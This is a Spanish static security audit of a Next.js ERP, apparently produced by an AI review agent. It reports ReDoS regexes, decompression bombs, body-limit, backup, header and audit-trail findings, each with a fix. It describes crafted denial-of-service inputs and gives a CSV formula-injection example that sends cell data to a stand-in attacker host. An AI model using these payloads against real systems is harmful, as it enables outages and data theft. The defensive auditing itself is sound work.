# Auditoría de seguridad — Agente 2: entrada no confiable, archivos, inyección, configuración y dependencias

Proyecto: ERP-SAT (Next.js 15 App Router + Server Actions, Prisma, PostgreSQL, Auth.js v5)
Fecha: 2026-11-11
Tipo de revisión: estática, de solo lectura. No se ejecutó la aplicación, no se tocó la base de datos y no se hicieron peticiones de red. Lo único ejecutado fueron dos mediciones de tiempo de expresiones regulares copiadas a un script aislado fuera del proyecto (ver H-01 y H-02).

Metodología: guía `scan-researcher.md` / `scan-verifier.md` del plugin claude-security. Cada hallazgo exige una ruta completa (fuente controlada por el atacante → operación peligrosa → sin mitigación efectiva en medio), leída de extremo a extremo. Lo que no se pudo cerrar así figura como **sospecha**, no como hallazgo. La severidad sigue la escala del plugin y, entre dos niveles, se tomó el inferior.

---

## 1. Alcance revisado

### Leído completo
- Los 18 route handlers de `src/app/api/**/route.ts`.
- Almacenamiento y subida: `src/server/documents/storage.ts`, `http.ts`, `logo.service.ts`, `pdf/image.ts`; `src/server/library/library.service.ts`; `src/server/inventory/equipment-photos.ts`; `src/server/operations/evidence.ts`; `src/server/quotes/field-visit.service.ts`, `tdr.service.ts`, `tdr-extract.ts`, `delete-project.service.ts`; `src/lib/images/webp.ts`; `src/lib/inventory/equipment.ts` (claves de foto); `src/server/ssoma/signature.ts`.
- Server Actions que reciben archivos: `almacen/importar/actions.ts`, `rrhh/personal/importar/actions.ts`, `cotizaciones/[quoteId]/tdr/actions.ts`, `biblioteca/actions.ts`.
- Importadores: `src/server/inventory/import.service.ts`, `src/lib/inventory/import-parse.ts`, `src/lib/hr/payroll-parse.ts` (carga y `fixIsoDateCells`), `src/lib/export/xlsx-chart.ts`.
- `src/app/(auth)/login/page.tsx`, `src/auth.ts` (solo el callback de redirección), `src/server/action-error.ts`, `toFailure` en `budget.service.ts`.
- Configuración: `next.config.ts`, `.env.example`, `.gitignore`, `package.json`, `scripts/db.mjs`, `scripts/backup.mjs`. De `.env` solo se listaron los nombres de las claves, nunca los valores.
- Código de terceros instalado, para confirmar comportamientos: `node_modules/exceljs/lib/xlsx/xlsx.js` (`load`), `node_modules/next/dist/server/app-render/action-handler.js` (límite de cuerpo), `node_modules/next-auth/lib/actions.js` y `node_modules/@auth/core/lib/init.js` (redirección).

### Revisado por búsqueda dirigida (grep + lectura de los fragmentos relevantes), no archivo completo
- Todas las apariciones de `$queryRaw`, `$executeRaw`, `$queryRawUnsafe`, `$executeRawUnsafe`, `Prisma.join` en `src`, `scripts` y `prisma`.
- `src/server/admin/users.service.ts` (líneas 40-100 y 150-240), `src/server/inventory/stock.service.ts` (SQL crudo).
- `prisma/migrations/**` y `prisma/sql/quote_lock_triggers.sql`: búsqueda de `SECURITY DEFINER`, `GRANT/REVOKE`, `EXECUTE` dinámico, roles, extensiones; listado de funciones y triggers.
- Componentes React: `dangerouslySetInnerHTML`, `innerHTML`, `href`/`src` no literales, `window.open`, `eval`, `new Function`.
- Generadores de exportación (`excel-generator.ts`, `sat-workbook.ts`, `schedule-xlsx.ts`, `tareo-xlsx.ts`, `payroll-template.ts`): solo las fórmulas y validaciones construidas con interpolación.
- `src/lib/quotes/tdr-parser.ts`: expresiones regulares aplicadas al texto extraído (líneas 255-403 leídas; el resto por grep).
- `src/server/documents/pdf/writer.ts`: codificación de cadenas.
- Versiones resueltas en `node_modules` de las dependencias principales.

### No cubierto
- `src/server/hr/payroll-import.service.ts` más allá de la lectura del archivo y la verificación de huella (reglas de negocio de la confirmación no auditadas).
- `src/lib/inventory/import-plan.ts` e `import-rules.ts` (solo el esquema `confirmImportSchema`).
- `scripts/import-apu.ts`, `scripts/limpiar-pruebas.ts`, `scripts/users.ts`, `scripts/seed-*.ts`, `prisma/seed*.ts`: solo grep de SQL crudo y de manejo de contraseñas; son utilidades de consola del operador.
- Generadores DOCX (`word-generator.ts`, `daily-report-docx.ts`, `procedure-docx.ts`, `safety-file-docx.ts`, `manual-generator.ts`) y `formula-eval.ts`: no leídos línea a línea. `formula-eval.ts` solo evalúa libros generados por el servidor (lo importa `sat-workbook.ts` y las pruebas), no archivos subidos.
- Cuerpo completo de los triggers SQL (solo inventario y búsqueda de patrones peligrosos).
- Revisión exhaustiva de XSS componente por componente: se hizo por patrones, no leyendo todos los `.tsx`.
- Dependencias: no se ejecutó `npm audit` (requiere red). Ver sección 5.
- Autenticación y RBAC (lo cubre el otro agente), salvo la comprobación de permisos de los route handlers de este alcance.
- Comportamiento dinámico: ningún hallazgo fue reproducido contra la aplicación en marcha.

---

## 2. Tabla resumen

| ID | Severidad | Título | Archivo:línea |
|----|-----------|--------|---------------|
| H-01 | Alta | ReDoS cuadrático al leer un TDR en Word: un .docx de pocos KB congela el servidor durante horas | `src/server/quotes/tdr-extract.ts:100` |
| H-02 | Alta | ReDoS cuadrático en `fixIsoDateCells` (carga masiva de personal), alcanzable con solo `hr:VIEW` | `src/lib/hr/payroll-parse.ts:67` |
| H-03 | Media | Bombas de descompresión: .docx/.xlsx subidos se descomprimen enteros en memoria sin tope | `src/server/quotes/tdr-extract.ts:189`, `:226`; `src/lib/inventory/import-parse.ts:134`; `src/lib/hr/payroll-parse.ts:58-66`, `:259` |
| H-04 | Media | El límite de 32 MB de Server Actions se aplica antes de autenticar (incluida la acción de login, pública) | `next.config.ts:9` |
| H-05 | Media | El respaldo omite en silencio los archivos (`storage`) cuando `DOCUMENT_STORAGE_DIR` está vacío o definido | `scripts/backup.mjs:26` |
| H-06 | Baja | Inyección de fórmulas en el CSV de insumos | `src/components/logistics/supply-plan-view.tsx:505` |
| H-07 | Baja | Importación de inventario: filas, nombre y huella SHA-256 del archivo los declara el cliente y se auditan sin verificar | `src/server/inventory/import.service.ts:189`, `:323`, `:334` |
| H-08 | Baja | Trazabilidad de auditoría: sin inmutabilidad en BD y pérdida de autoría al eliminar un usuario | `prisma/schema.prisma:529`; `src/server/admin/users.service.ts:196-207` |
| H-09 | Baja | Sin cabeceras de seguridad globales (clickjacking, HSTS, CSP) y sin `middleware.ts` | `next.config.ts:3-11` |

Sospechas (no verificadas, no cuentan como hallazgo): S-01 PDF malicioso contra pdf.js en el hilo principal; S-02 hojas Excel con dimensiones declaradas enormes; S-03 WebP con cabecera VP8X inconsistente hacia `sharp`.

---

## 3. Hallazgos

### H-01 — ReDoS cuadrático al leer un TDR en Word (Alta)

**Descripción.** `parseDocumentXml` recorre `word/document.xml` con una expresión regular cuya segunda alternativa, `<[^>]*>`, consume hasta el final de la cadena cuando no encuentra `>` y luego retrocede. Si el XML contiene muchos `<` sin `>`, cada posición repite ese barrido: coste O(n²). La función es síncrona y corre en el hilo único de Node, así que mientras dura no se atiende ninguna otra petición.

**Evidencia.**
- `src/server/quotes/tdr-extract.ts:100`
  ```ts
  const TAG = /<(\/?)w:(tbl|tr|tc|p|t|tab|br|cr)(?=[\s>/])[^>]*?(\/?)>|<[^>]*>|([^<]+)/g;
  ```
  y su uso en `:113` (`for (const m of xml.matchAll(TAG))`).
- Ruta completa: `uploadTdrAction` (`src/app/(erp)/cotizaciones/[quoteId]/tdr/actions.ts:26-30`, exige `quote:UPDATE`) → `uploadTdr` (`tdr.service.ts:109` detecta formato, `:124` llama a `extractTdr`) → `extractTdr` (`tdr-extract.ts:392`) → `extractDocx` (`:187-191`) → `parseDocumentXml`.
- No hay tope sobre el tamaño del XML descomprimido: `TDR_MAX_BYTES` (25 MB, `:29`) limita el archivo comprimido; `MAX_TEXT` (`:31`) se aplica después del análisis.
- Medición aislada (script fuera del proyecto, con la regex copiada literal y una entrada de solo `<`): 10 000 caracteres → 0,27 s; 20 000 → 1,1 s; 40 000 → 3,3 s; 80 000 → 14,5 s. Crecimiento cuadrático confirmado. Extrapolado: 1 MB ≈ 40 min, 5 MB ≈ 15 h.

**Escenario de explotación.** Un usuario con rol que tenga `quote:UPDATE` (comercial) prepara un .docx válido como ZIP cuyo `word/document.xml` son 5 MB del carácter `<`. Comprimido pesa unos pocos KB. Lo sube como TDR en cualquier cotización no SUPERADA. El proceso de Node queda bloqueado dentro de `matchAll` durante horas; el ERP deja de responder para todos. El archivo aún no se ha guardado ni auditado en ese punto (la escritura y el `auditLog` vienen después, `tdr.service.ts:132-167`), así que no queda rastro de quién lo hizo. Tras reiniciar puede repetirse.

**Impacto.** Denegación de servicio total y persistente (hasta reinicio manual) con una sola petición pequeña. Sin impacto en confidencialidad ni integridad.

**Corrección recomendada.**
1. Rechazar antes de analizar si el XML descomprimido supera un tope razonable (p. ej. 20 MB), ver H-03.
2. Sustituir la alternativa `<[^>]*>` por un recorrido lineal (buscar `>` con `indexOf` desde cada `<`; si no hay, cortar) o usar un analizador SAX.
3. Idealmente mover la extracción de TDR a un worker thread con tiempo máximo, para que ningún archivo pueda bloquear el hilo principal.

**Confianza.** Alta en el defecto y en la ruta (leídos y medidos). No reproducido contra la aplicación en marcha.

---

### H-02 — ReDoS cuadrático en `fixIsoDateCells` (Alta)

**Descripción.** Antes de cargar la planilla, `fixIsoDateCells` reescribe las celdas de fecha ISO con un `replace` cuya parte inicial `<c\b([^>]*?)\st="d"` se extiende hasta el siguiente `>` desde cada `<c`. Con muchos `<c` y ningún `>` el coste es O(n²), de nuevo síncrono en el hilo principal.

**Evidencia.**
- `src/lib/hr/payroll-parse.ts:66-67`
  ```ts
  if (!xml.includes('t="d"')) continue;
  const fixed = xml.replace(/<c\b([^>]*?)\st="d"([^>]*)>\s*<v>([^<]*)<\/v>/g, …
  ```
- Ruta completa: `previewPayrollImportAction` (`src/app/(erp)/rrhh/personal/importar/actions.ts:27-31`, exige solo `hr:VIEW`) → `previewPayrollImport` (`payroll-import.service.ts:164-168`) → `readWorkbook` (`:156-158`) → `parsePayrollWorkbook` (`payroll-parse.ts:256-257`) → `fixIsoDateCells`.
- Se aplica a toda entrada `xl/worksheets/*.xml` del ZIP (`:59`), sin tope de tamaño descomprimido.
- Medición aislada con la regex copiada literal y la entrada `"<c".repeat(n) + ' t="d"'`: 20 000 caracteres → 0,19 s; 40 000 → 0,99 s; 80 000 → 4,1 s. Cuadrático. Extrapolado a 5 MB: varias horas.

**Escenario de explotación.** Un usuario con `hr:VIEW` (permiso de lectura) sube a «Carga masiva de personal › Vista previa» un .xlsx cuyo `xl/worksheets/sheet1.xml` es `<c` repetido 2,5 millones de veces seguido de ` t="d"`. El archivo pesa pocos KB. El servidor queda bloqueado durante horas. La vista previa no escribe auditoría.

**Impacto.** Igual que H-01: caída total del ERP. Aquí el requisito es menor (permiso de solo lectura de RR. HH.).

**Corrección recomendada.** Limitar el tamaño descomprimido de cada hoja antes del `replace`; reescribir el patrón para que no pueda cruzar otra etiqueta (`<c\b([^<>]*?)\st="d"([^<>]*)>`), lo que acota cada intento al siguiente `<`; o procesar la hoja con un analizador de flujo. Considerar exigir `hr:CREATE` también para la vista previa.

**Confianza.** Alta en el defecto y la ruta (leídos y medidos). No reproducido contra la aplicación en marcha.

---

### H-03 — Bombas de descompresión en .docx/.xlsx subidos (Media)

**Descripción.** Todos los puntos que abren un Office subido validan el tamaño del archivo comprimido, pero después descomprimen entradas completas en memoria sin límite. DEFLATE alcanza razones cercanas a 1000:1, de modo que un archivo dentro del límite puede expandirse a varios GB.

**Evidencia.**
- TDR Word: `src/server/quotes/tdr-extract.ts:188-189`
  ```ts
  const zip = await JSZip.loadAsync(bytes);
  const xml = await zip.file("word/document.xml")?.async("string");
  ```
- TDR Excel: `tdr-extract.ts:225-226` (`await wb.xlsx.load(bytes …)`). `MAX_SHEET_ROWS`/`MAX_SHEET_COLS` (`:33-34`) se aplican después de cargar todo el libro.
- Inventario: `src/lib/inventory/import-parse.ts:132-134` (`wb.xlsx.load`), alcanzable desde `previewInventoryImportAction` con solo `inventory:VIEW` (`almacen/importar/actions.ts:17`), hasta 30 MB.
- Planilla: `src/lib/hr/payroll-parse.ts:58-66` (cada hoja con `.async("string")`) y `:259` (`wb.xlsx.load`), con solo `hr:VIEW`, hasta 15 MB.
- exceljs 4.4.0 descomprime **todas** las entradas del ZIP, las reconozca o no: `node_modules/exceljs/lib/xlsx/xlsx.js:279-308` (`JSZip.loadAsync(buffer)` y, por cada entrada, `entry.async('nodebuffer')` o `entry.async('string')` antes del `switch` que decide qué hacer con ella).
- Límites de entrada: 25 MB (TDR), 30 MB (inventario), 15 MB (planilla), dentro del máximo de 32 MB de `next.config.ts:9`.

**Escenario de explotación.** Un usuario con `inventory:VIEW` sube a la vista previa de importación un .xlsx de 20-30 MB que contiene una entrada de ceros de 20 GB. exceljs intenta materializarla; el proceso agota la memoria y el sistema operativo lo mata (o lanza `Invalid string length` tras haber reservado cientos de MB, repetible en paralelo). El ERP cae para todos.

**Impacto.** Denegación de servicio por agotamiento de memoria. Se califica Media y no Alta porque el proceso muere en lugar de quedarse colgado: con un supervisor de procesos se recupera solo, aunque el ataque es repetible.

**Corrección recomendada.** Antes de extraer, recorrer el directorio central del ZIP y sumar los tamaños descomprimidos declarados; rechazar si el total o una entrada superan un tope (p. ej. 100 MB total, 30 MB por entrada) o si hay demasiadas entradas. Como el tamaño declarado puede mentir, extraer además por flujo contando bytes y abortar al pasar el tope. Mover el análisis a un worker con límite de memoria (`resourceLimits`).

**Confianza.** Alta en la ausencia de límites (código propio y de exceljs leídos). Media en el efecto exacto (caída frente a excepción), que depende de la memoria del equipo y no se ejecutó.

---

### H-04 — Límite de 32 MB de Server Actions aplicado antes de autenticar (Media)

**Descripción.** `bodySizeLimit: "32mb"` es global: vale para cualquier Server Action, incluida `login`, que es pública. Next.js lee y decodifica el cuerpo completo antes de invocar la acción, por lo que las comprobaciones de permiso (`requirePermission`) llegan cuando los 32 MB ya están en memoria. No hay `middleware.ts` que filtre antes.

**Evidencia.**
- `next.config.ts:9`: `serverActions: { bodySizeLimit: "32mb" },`
- Acción pública: `src/app/(auth)/login/page.tsx:16-17` (`async function login(formData: FormData) { "use server"; …`). Su identificador viaja en el HTML del formulario de `/login`.
- `node_modules/next/dist/server/app-render/action-handler.js:479-480` calcula el límite; `:644-659` y `:688-700` decodifican el cuerpo (busboy / `formData()`) y solo después se ejecuta la acción. La única condición previa es que el identificador de acción exista.
- `src/middleware.ts` no existe.

**Escenario de explotación.** Un atacante sin cuenta, con acceso de red al ERP, obtiene el identificador de la acción de login del HTML de `/login` y lanza en paralelo decenas de peticiones `multipart/form-data` de 32 MB contra ella. Cada una obliga al servidor a almacenar el cuerpo en memoria antes de rechazar las credenciales. Con el valor por defecto (1 MB) el mismo ataque cuesta 32 veces más ancho de banda.

**Impacto.** Agotamiento de memoria y degradación o caída del servicio sin autenticación. Limitado a disponibilidad y dependiente de que el atacante alcance el servidor por red (en una LAN interna, cualquier equipo).

**Corrección recomendada.** Dejar el límite global en el valor por defecto y mover las subidas grandes (TDR, biblioteca, inventario, fotos) a route handlers propios que autentiquen primero y lean el cuerpo por flujo con su propio tope. Si se mantiene el diseño actual, poner delante un proxy inverso que limite a ~1 MB toda ruta que no sea de subida y aplique límite de frecuencia a `/login`.

**Confianza.** Media. La configuración y el orden de decodificación están leídos en el código; el consumo real de memoria por petición no se midió.

---

### H-05 — El respaldo omite `storage` según el valor de `DOCUMENT_STORAGE_DIR` (Media)

**Descripción.** `backup.mjs` decide qué carpeta de archivos copiar con el operador `??`, que no trata la cadena vacía como ausente, y además reutiliza una variable que en la aplicación significa otra cosa (la subcarpeta de documentos, no la raíz de `storage`).

**Evidencia.**
- `scripts/backup.mjs:26`: `const storage = process.env.DOCUMENT_STORAGE_DIR ?? path.join(app, "storage");`
- `.env.example:16` distribuye `DOCUMENT_STORAGE_DIR=""`. `process.loadEnvFile` (`backup.mjs:21`) la carga como cadena vacía; `"" ?? x` es `""`.
- `backup.mjs:92`: `if (existsSync(storage))` es falso para `""`, así que el bloque que copia los archivos no se ejecuta y no se informa de error; el manifiesto registra `storage: 0 archivos`.
- La aplicación sí trata el vacío como ausente: `src/server/documents/storage.ts:11` usa `||`.
- Si la variable tiene valor, la aplicación la usa como raíz de **documentos** (`storage.ts:11`), mientras que TDR, evidencias, visitas y equipos siguen en `./storage/{tdr,evidencias,visitas,equipos}` (`tdr.service.ts:30`, `evidence.ts:26`, `field-visit.service.ts:26`, `equipment-photos.ts:19`). El respaldo copiaría solo la primera.
- En la restauración ocurre lo mismo en espejo (`backup.mjs:149-152`).

**Escenario.** No es un ataque sino un fallo de resiliencia con consecuencias de seguridad. Quien instala copia `.env.example` a `.env` y deja `DOCUMENT_STORAGE_DIR=""` como viene. Cada `npm run backup` termina con «Listo» pero sin FCC emitidos, TDR, evidencias fotográficas ni biblioteca. Tras una pérdida de disco o un ransomware se restaura la base de datos y todos los documentos aparecen como «SIN_ARCHIVO»; los FCC firmados y las evidencias de obra son irrecuperables. En el `.env` actual del proyecto la clave no está presente, así que hoy se usa la ruta por defecto y el respaldo sí incluye `storage`; el defecto se activa al seguir la plantilla o al definir la variable.

**Impacto.** Pérdida silenciosa e irreversible de documentos con valor probatorio en el momento de necesitar el respaldo.

**Corrección recomendada.** Respaldar siempre `path.join(app, "storage")` completo y, además, cada raíz configurada (`DOCUMENT_STORAGE_DIR`, `TDR_STORAGE_DIR`, `EVIDENCE_STORAGE_DIR`, `FIELD_VISIT_STORAGE_DIR`, `EQUIPMENT_STORAGE_DIR`) usando `||`. Fallar con código de salida distinto de cero si alguna carpeta esperada no existe o queda con 0 archivos habiendo filas en la base. Aplicar lo mismo a `ERP_PG_DATA` (`backup.mjs:25`, `db.mjs:33-35`).

**Confianza.** Alta en la lógica (leída). No se ejecutó el script.

Nota relacionada, sin severidad propia: el respaldo se escribe sin cifrar en `..\backups` (`backup.mjs:84`) e incluye el clúster completo de PostgreSQL con los hashes de contraseñas. El propio script avisa de que `.env` no se incluye. Conviene restringir los permisos de esa carpeta y cifrar las copias que salgan del equipo.

---

### H-06 — Inyección de fórmulas en el CSV de insumos (Baja)

**Descripción.** La exportación CSV del plan de abastecimiento escapa comillas, comas y saltos de línea, pero no neutraliza valores que empiezan por `=`, `+`, `-` o `@`. Excel los interpreta como fórmulas al abrir el archivo.

**Evidencia.** `src/components/logistics/supply-plan-view.tsx:503-517`
```ts
const cell = (v: string | number) => {
  const s = String(v);
  return /[",\n]/.test(s) ? `"${s.replace(/"/g, '""')}"` : s;
};
```
Las columnas incluyen `r.code`, `r.name`, `r.unit` (maestro de recursos; `src/server/logistics/supply-plan.ts:35`) y los códigos de partida (`r.sources`), todos editables por usuarios. Los nombres de recurso también entran por la importación de inventario desde un Excel externo (`import.service.ts`, creación de recursos con `name` tomado del archivo).

**Escenario de explotación.** Un usuario con permiso para crear recursos, o quien prepare el Excel de inventario que otro importa, nombra un material `=HYPERLINK("http://atacante/?d="&A1,"Ver ficha")` o una fórmula DDE. Un usuario de logística abre la cotización que usa ese recurso, pulsa «CSV» y abre el archivo en Excel: la celda es una fórmula activa que puede filtrar datos de la hoja al hacer clic o, si el usuario acepta los avisos de Excel, lanzar un comando.

**Impacto.** Ejecución de fórmulas en el equipo de la víctima. Requiere su participación y, para lo más grave, que acepte advertencias de Excel.

**Corrección recomendada.** En `cell`, si el texto empieza por `=`, `+`, `-`, `@`, tabulador o retorno de carro, anteponer `'` y entrecomillar siempre. Mejor aún, ofrecer esta exportación en .xlsx como el resto (exceljs escribe las cadenas como texto).

**Confianza.** Alta en el defecto. La gravedad práctica depende de la configuración de Excel del usuario.

---

### H-07 — Importación de inventario: contenido y huella del archivo declarados por el cliente (Baja)

**Descripción.** La confirmación de la importación de inventario no recibe el archivo: recibe del navegador las filas, el nombre del archivo y su SHA-256, y los registra en `inventory_imports` y en la auditoría como si describieran el Excel revisado. El servidor valida el formato de la huella, no que corresponda a las filas. La carga masiva de personal sí lo hace bien (reenvía el archivo y compara la huella, `payroll-import.service.ts:237-238`).

**Evidencia.**
- `src/app/(erp)/almacen/importar/actions.ts:35-38`: `confirmInventoryImportAction(payload: unknown)`.
- `src/server/inventory/import.service.ts:189-190`: `const input = confirmImportSchema.parse(raw); const lines = analyzeRows(input.rows);`
- `src/lib/inventory/import-plan.ts:614-622`: `sha256: z.string().regex(/^[0-9a-f]{64}$/…)`, `rows: z.array(importRowSchema)…max(5000)`.
- `import.service.ts:323` y `:334`: `sha256: input.sha256` se guarda en el lote y en `auditLog.after`.

**Escenario de explotación.** Un usuario con `inventory:CREATE` previsualiza el Excel institucional y, al confirmar, envía a la acción un `payload` con filas distintas (cantidades o costos alterados, ítems añadidos) conservando `fileName` y `sha256` del archivo legítimo. El kardex recibe saldos iniciales que nunca estuvieron en el archivo y la traza del lote señala al Excel auténtico como origen. Una revisión posterior que compare la huella con el archivo guardado por el área no detecta nada.

**Impacto.** La huella deja de servir como evidencia del origen de los saldos. No amplía lo que el usuario ya puede registrar (los ajustes sobre stock existente siguen exigiendo `inventory:UPDATE`, `import.service.ts` línea de `adjustments`), por eso Baja.

**Corrección recomendada.** Igual que en RR. HH.: en la confirmación reenviar el archivo, recalcular la huella en el servidor, volver a leer las filas del archivo y aceptar del cliente solo las decisiones por fila (categoría, omitir). Como alternativa, guardar el archivo en la vista previa bajo su huella y confirmar por referencia.

**Confianza.** Alta (ruta leída completa).

---

### H-08 — Trazabilidad de auditoría: sin inmutabilidad y pérdida de autoría (Baja)

**Descripción.** Dos debilidades del registro de auditoría como evidencia:
1. `audit_logs` no tiene trigger que impida `UPDATE`/`DELETE`, a diferencia de `inventory_movements` o de las líneas base del cronograma. La integridad depende solo de que el código de la aplicación no lo haga.
2. Al eliminar un usuario, la llave foránea pone `userId` a `NULL` y la fila no guarda nombre ni correo, de modo que todo el historial de esa persona queda anónimo. Con borrado forzado, además, la autoría de sus registros de negocio se reasigna al administrador que lo elimina.

**Evidencia.**
- `prisma/schema.prisma:529`: `user User? @relation(fields: [userId], references: [id], onDelete: SetNull)`; migración `20261108121427_init/migration.sql:1139` (`ON DELETE SET NULL`).
- Triggers existentes: `trg_inventory_movements_immutable` (`20261109000000…/migration.sql:80`), `trg_schedule_baselines_immutable` (`20261110000000…/migration.sql:375`). Ninguno sobre `audit_logs` (búsqueda en `prisma/` sin resultados).
- `src/server/admin/users.service.ts:196-203`: por cada tabla con FK restrictiva, `DISABLE TRIGGER USER`, `UPDATE … SET col = admin.id WHERE col = userId`, `ENABLE TRIGGER USER`; `:207` borra el usuario.
- Las columnas `ip` y `userAgent` del modelo (`schema.prisma:525-526`) no se rellenan en ningún `auditLog.create` de `src` (búsqueda sin resultados).
- En el código de aplicación no hay ningún `auditLog.update` ni `auditLog.delete` (búsqueda sin resultados), lo que es correcto.

**Escenario de explotación.** Un administrador (o quien comprometa una cuenta ADMIN) realiza acciones con un usuario secundario y luego lo elimina con «forzar»: las entradas de auditoría de ese usuario quedan sin autor identificable y sus aprobaciones, partes y movimientos pasan a figurar a nombre del administrador. Queda una única entrada `DELETE User` con el correo, pero no hay forma de saber qué entradas anteriores eran suyas. Por otro lado, cualquier fallo que permita SQL arbitrario con el rol de la aplicación podría borrar o editar la auditoría sin obstáculo, ya que ese rol es dueño de las tablas (necesario para los `ALTER TABLE … DISABLE TRIGGER` de `users.service.ts:198` y `delete-project.service.ts:144`).

**Impacto.** Debilita el no repudio. Requiere privilegio de administrador, por eso Baja.

**Corrección recomendada.** Añadir a `audit_logs` columnas con el correo y nombre del actor en el momento del hecho; trigger `BEFORE UPDATE OR DELETE` que lo impida (permitiendo solo el `SET NULL` de la FK, o mejor sustituir el borrado físico de usuarios por desactivación); rellenar `ip` y `userAgent`. A medio plazo, separar el rol dueño del esquema (migraciones y operaciones administrativas) del rol con que corre la aplicación.

**Confianza.** Alta en los hechos descritos. La valoración de la política de borrado de usuarios corresponde también al agente de autenticación/RBAC.

---

### H-09 — Sin cabeceras de seguridad globales (Baja)

**Descripción.** Verificado de forma independiente: `next.config.ts` no define `headers()` y no existe `src/middleware.ts`, así que las páginas se sirven sin `X-Frame-Options` ni `Content-Security-Policy: frame-ancestors`, sin `Strict-Transport-Security`, sin `Referrer-Policy` y con `X-Powered-By: Next.js`. Los route handlers de descarga sí envían `X-Content-Type-Options: nosniff` (y el logo, además, `Content-Security-Policy: default-src 'none'`), pero eso no cubre el HTML de la aplicación.

**Evidencia.** `next.config.ts:3-11` (objeto completo: `reactStrictMode`, `serverExternalPackages`, `experimental.serverActions`). `.env.example:7` propone `AUTH_URL="http://localhost:3000"` (HTTP).

**Escenario de explotación.** Un sitio externo que la víctima visita con sesión abierta en el ERP lo incrusta en un `iframe` invisible y la induce a hacer clic sobre controles reales (aprobar una cotización, eliminar un registro). La protección de origen de Server Actions no lo impide porque la petición sale del propio ERP enmarcado. Depende de que la cookie de sesión se envíe dentro del marco (`SameSite=Lax` lo bloquea en marcos de otro sitio en navegadores actuales, pero no entre subdominios del mismo sitio).

**Impacto.** Clickjacking condicionado y ausencia de defensa en profundidad frente a XSS; exposición a degradación a HTTP si se publica sin HSTS.

**Corrección recomendada.** En `next.config.ts`, `poweredByHeader: false` y un `headers()` para `/(.*)` con `X-Frame-Options: DENY` (o CSP `frame-ancestors 'none'`), `X-Content-Type-Options: nosniff`, `Referrer-Policy: strict-origin-when-cross-origin`, `Permissions-Policy` restrictiva y, al publicar tras HTTPS, `Strict-Transport-Security`. Valorar una CSP con nonce para scripts.

**Confianza.** Alta en la ausencia. La explotabilidad del clickjacking es media-baja por `SameSite`.

---

## 4. Sospechas (no verificadas)

- **S-01 — PDF malicioso contra pdf.js en el hilo principal.** `extractPdf` (`tdr-extract.ts:289-343`) ejecuta pdf.js 5.4.624 con el «worker falso» en el mismo hilo, sin tiempo máximo. Limita a 150 páginas y desactiva `eval` y fuentes del sistema (bien), pero un PDF con flujos de contenido patológicos podría ocupar la CPU o la memoria. No se construyó ni probó ningún caso. Mitigación: worker thread con límite de tiempo y memoria.
- **S-02 — Hojas Excel con dimensiones enormes.** `import-parse.ts:73-77` y `:106` iteran hasta `ws.rowCount` y `ws.columnCount` sin tope (la planilla sí acota columnas a 200, `payroll-parse.ts:137`). Una hoja con una sola celda en la fila 1 048 576 o la columna 16 384 obligaría a crear cientos de miles de objetos de fila/celda. No medido.
- **S-03 — WebP con cabecera inconsistente.** `preparePhoto` valida dimensiones leyendo solo la cabecera (`webp.ts:69-73`, tope 8000 px en `evidence.ts:87`); después `photoForDocument` entrega el archivo a `sharp` (`evidence.ts:146`). Si libwebp aceptara un lienzo VP8X pequeño con un cuadro mayor, el tope se eludiría hasta el límite por defecto de sharp (~268 MP). No verificado; fijar `limitInputPixels` explícito en la llamada a `sharp` lo cierra de todos modos.

---

## 5. Dependencias

Versiones resueltas en `node_modules`: next 15.5.29, react / react-dom 19.3.1, next-auth 5.0.0-beta.32, @auth/core 0.41.3, @prisma/client 6.19.3, exceljs 4.4.0, jszip 3.10.2, pdfjs-dist 5.4.624, sharp 0.35.5, docx 9.15.3, zod 3.25.76, vitest 2.1.9, vite 5.4.21.

- No identifiqué con certeza ningún aviso grave vigente para estas versiones. Los que conozco y comprobé quedan fuera de rango: el salto de middleware de Next (corregido en 15.2.3; además aquí no hay middleware), la ejecución remota en React Server Components de finales de 2025 (corregida en la rama 15.5 mucho antes de la .29) y la ejecución de código en pdf.js por fuentes (corregida en 4.2.67; además `isEvalSupported: false` en `tdr-extract.ts:294`).
- **Por verificar con `npm audit`** (no ejecutado: requiere red): next 15.5.29, next-auth 5.0.0-beta.32 (sigue siendo una versión beta), y la cadena transitiva de exceljs 4.4.0, que arrastra paquetes sin mantenimiento (`unzipper` 0.10.14, `fstream` 1.0.12, `rimraf` 2.7.1, `glob` 7.2.3, `inflight` 1.0.6, `archiver` 5.3.2, `fast-csv` 4.3.6, `tmp` 0.2.7, `uuid` 8.3.2).
- exceljs 4.4.0 no ofrece ningún límite de descompresión (ver H-03); es un riesgo del diseño de la librería, no un aviso publicado que yo pueda citar.

---

## 6. Revisado sin hallazgos

- **Confinamiento de rutas de almacenamiento.** La comprobación `path.resolve(root, key)` + `startsWith(root + path.sep)` está presente en los cinco módulos: `storage.ts:14-19`, `equipment-photos.ts:22-27`, `evidence.ts:29-34`, `field-visit.service.ts:29-34`, `tdr.service.ts:33-38`. Todas las lecturas, escrituras y borrados pasan por ella. En Windows es correcta y falla en cerrado: una clave absoluta, UNC o relativa a unidad (`c:foo`) produce un prefijo distinto y se rechaza. Además las claves no proceden del usuario: se construyen en el servidor con UUID, hash o identificadores saneados (`safeSegment`, `safe`, `safeFolder`, código de biblioteca restringido a `[A-Za-z0-9._-]`) y se leen de la base de datos. `CompanySetting["company.logo"].storageKey` solo lo escribe `logo.service.ts`.
- **Borrado recursivo en `delete-project.service.ts:224-231`.** Los identificadores salen de la base de datos dentro de la transacción y se filtran con `/^[a-z0-9]+$/i` antes de `rm`; no hay forma de inyectar separadores ni `..`. `removeQuoteTdrFolder` / `removeQuoteVisitFolder` pasan además por `resolveKey`.
- **Tipo de archivo y XSS almacenado por archivos servidos en línea.** Biblioteca: lista blanca de extensiones, MIME derivado de la extensión y firma comprobada (`library.service.ts:52-70`); solo PDF e imágenes JPEG/PNG van `inline`. TDR: formato por contenido, solo PDF `inline`. Fotos: firma + cabecera, MIME fijado por el servidor. No se admite SVG ni HTML en ningún punto, todas las respuestas llevan `nosniff`, y el nombre de archivo nunca determina el `Content-Type` salvo por la lista blanca. Un políglota se serviría como PDF/imagen, no como HTML.
- **Imágenes.** Decodificador PNG propio con tope de 6000 px por lado y 16 MP y `inflateSync` con `maxOutputLength` (`pdf/image.ts:39-40`, `:213`); JPEG se incrusta sin decodificar; logo limitado a 1 MB; fotos a 3 MB y 8000 px; firmas SSOMA a 200 KB con firma PNG.
- **Cabeceras de descarga (`http.ts`).** El nombre ASCII elimina todo lo que no sea `\x20-\x7e` (incluidos CR/LF) y sustituye comillas y barra invertida; `filename*` usa `encodeURIComponent`. Sin inyección de cabeceras.
